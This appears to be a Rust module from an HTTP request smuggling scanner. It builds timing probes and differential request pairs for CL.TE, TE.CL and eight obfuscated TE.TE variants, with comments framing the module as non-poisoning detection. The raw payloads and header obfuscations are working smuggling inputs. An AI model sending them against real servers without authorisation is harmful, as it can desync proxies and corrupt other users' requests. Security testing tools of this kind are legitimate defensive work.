//! The smuggling techniques and the exact bytes each one sends.
//!
//! Each technique produces two kinds of request:
//!
//! * a **timing** request, safe to send on its own: against a vulnerable pair
//!   it makes the back-end wait for bytes that never arrive, so the response
//!   is delayed (or never comes). It poisons nothing — only the attacker's
//!   own connection stalls.
//! * a **differential** pair — an *attack* request that smuggles a prefix,
//!   then the attacker's *own* follow-up `GET` on the same connection. On a
//!   vulnerable pair the smuggled prefix corrupts the follow-up so it draws a
//!   different response (an unknown method is `405`/`400`). Both requests are
//!   the attacker's; nothing waits for another user.
//!
//! The payloads are the canonical PortSwigger ones (CL.TE / TE.CL) and, for
//! TE.TE, a CL.TE-shaped timing probe whose `Transfer-Encoding` header is
//! obfuscated so that exactly one server on the path honours it.

use crate::request::{clean_get, write_request};

/// A `Transfer-Encoding` obfuscation that one server may honour and another
/// ignore. `lines` are the raw header line(s) written in place of a plain
/// `Transfer-Encoding: chunked`.
#[derive(Debug, Clone, Copy)]
pub struct TeObfuscation {
    pub name: &'static str,
    pub lines: &'static [&'static str],
}

/// The obfuscations tried for TE.TE. Each is paired with a `Content-Length`
/// so a server that ignores the obfuscated header falls back to `CL`.
pub const TE_OBFUSCATIONS: &[TeObfuscation] = &[
    TeObfuscation {
        name: "space-before-colon",
        lines: &["Transfer-Encoding : chunked"],
    },
    TeObfuscation {
        name: "tab-before-value",
        lines: &["Transfer-Encoding:\tchunked"],
    },
    TeObfuscation {
        name: "leading-space-fold",
        lines: &[" Transfer-Encoding: chunked"],
    },
    TeObfuscation {
        name: "vertical-tab",
        lines: &["Transfer-Encoding:\x0bchunked"],
    },
    TeObfuscation {
        name: "duplicate-header",
        lines: &["Transfer-Encoding: chunked", "Transfer-Encoding: identity"],
    },
    TeObfuscation {
        name: "quoted-value",
        lines: &["Transfer-Encoding: \"chunked\""],
    },
    TeObfuscation {
        name: "bad-name-suffix",
        lines: &["Transfer-Encoding: chunkedX"],
    },
    TeObfuscation {
        name: "underscore-name",
        lines: &["Transfer_Encoding: chunked"],
    },
];

/// Which desync a technique targets.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Technique {
    /// Front-end `Content-Length`, back-end `Transfer-Encoding`.
    ClTe,
    /// Front-end `Transfer-Encoding`, back-end `Content-Length`.
    TeCl,
    /// Both support `Transfer-Encoding`; an obfuscated header splits them.
    TeTe(&'static str),
}

impl Technique {
    /// A stable id used in finding check-ids and the technique list.
    pub fn id(&self) -> String {
        match self {
            Technique::ClTe => "cl.te".into(),
            Technique::TeCl => "te.cl".into(),
            Technique::TeTe(name) => format!("te.te/{name}"),
        }
    }

    pub fn label(&self) -> &'static str {
        match self {
            Technique::ClTe => "CL.TE",
            Technique::TeCl => "TE.CL",
            Technique::TeTe(_) => "TE.TE",
        }
    }

    /// CWE-444: inconsistent interpretation of HTTP requests.
    pub fn cwe(&self) -> u32 {
        444
    }

    /// The `Transfer-Encoding` header line(s) this technique writes.
    fn te_lines(&self) -> Vec<String> {
        match self {
            Technique::ClTe | Technique::TeCl => vec!["Transfer-Encoding: chunked".into()],
            Technique::TeTe(name) => TE_OBFUSCATIONS
                .iter()
                .find(|o| o.name == *name)
                .map(|o| o.lines.iter().map(|l| l.to_string()).collect())
                .unwrap_or_else(|| vec!["Transfer-Encoding: chunked".into()]),
        }
    }

    /// The timing probe bytes. A vulnerable pair delays or never answers it.
    pub fn timing_request(&self, host: &str, target: &str) -> Vec<u8> {
        let te = self.te_lines();
        match self {
            // Front-end CL forwards only 4 bytes (`1\r\nA`); the TE back-end
            // reads chunk size 1, one byte, then waits for the next chunk.
            Technique::ClTe | Technique::TeTe(_) => {
                let mut lines = vec![format!("Host: {host}")];
                lines.extend(te);
                lines.push("Content-Length: 4".into());
                write_request("POST", target, &lines, b"1\r\nA\r\nX")
            }
            // Front-end TE reads the `0` terminator and forwards a 5-byte
            // body; the CL back-end waits for the 6th byte.
            Technique::TeCl => {
                let mut lines = vec![format!("Host: {host}")];
                lines.push("Content-Length: 6".into());
                lines.extend(te);
                write_request("POST", target, &lines, b"0\r\n\r\nX")
            }
        }
    }

    /// The differential pair: the attack request, then the attacker's own
    /// follow-up `GET`. On a vulnerable pair the follow-up draws a different
    /// response than [`clean_victim`]. The `canary` is a short token placed in
    /// the smuggled path so a reflected prefix is attributable to this probe.
    pub fn differential(&self, host: &str, target: &str, canary: &str) -> (Vec<u8>, Vec<u8>) {
        let victim = clean_get(target, host);
        let te = self.te_lines();
        let attack = match self {
            // Smuggle a single leading `G`. The TE back-end ends request 1 at
            // the `0` chunk, leaving `G` to prefix the follow-up: `GGET …`.
            Technique::ClTe | Technique::TeTe(_) => {
                let body = b"0\r\n\r\nG";
                let mut lines = vec![format!("Host: {host}")];
                lines.push(format!("Content-Length: {}", body.len()));
                lines.extend(te);
                write_request("POST", target, &lines, body)
            }
            // Smuggle a whole request. The CL back-end stops after 4 body
            // bytes (`2b\r\n`), so the smuggled `GET /<canary>` is parsed as
            // the next request and answered oddly (404/405).
            Technique::TeCl => {
                let smuggled = format!(
                    "GET /{canary} HTTP/1.1\r\nHost: {host}\r\nContent-Length: 10\r\n\r\nx="
                );
                let body = format!("{:x}\r\n{smuggled}\r\n0\r\n\r\n", smuggled.len());
                let mut lines = vec![format!("Host: {host}")];
                lines.push("Content-Length: 4".into());
                lines.extend(te);
                write_request("POST", target, &lines, body.as_bytes())
            }
        };
        (attack, victim)
    }
}

/// A clean follow-up `GET`, the differential baseline (sent alone).
pub fn clean_victim(host: &str, target: &str) -> Vec<u8> {
    clean_get(target, host)
}

/// Every technique a scan runs, CL.TE and TE.CL first, then each TE.TE
/// obfuscation.
pub fn catalogue() -> Vec<Technique> {
    let mut v = vec![Technique::ClTe, Technique::TeCl];
    v.extend(TE_OBFUSCATIONS.iter().map(|o| Technique::TeTe(o.name)));
    v
}

/// A one-line description of a technique, for the `techniques` listing.
pub fn describe(t: &Technique) -> String {
    match t {
        Technique::ClTe => {
            "Front-end honours Content-Length, back-end honours Transfer-Encoding".into()
        }
        Technique::TeCl => {
            "Front-end honours Transfer-Encoding, back-end honours Content-Length".into()
        }
        Technique::TeTe(name) => {
            format!("Both honour Transfer-Encoding; obfuscation {name:?} splits them")
        }
    }
}
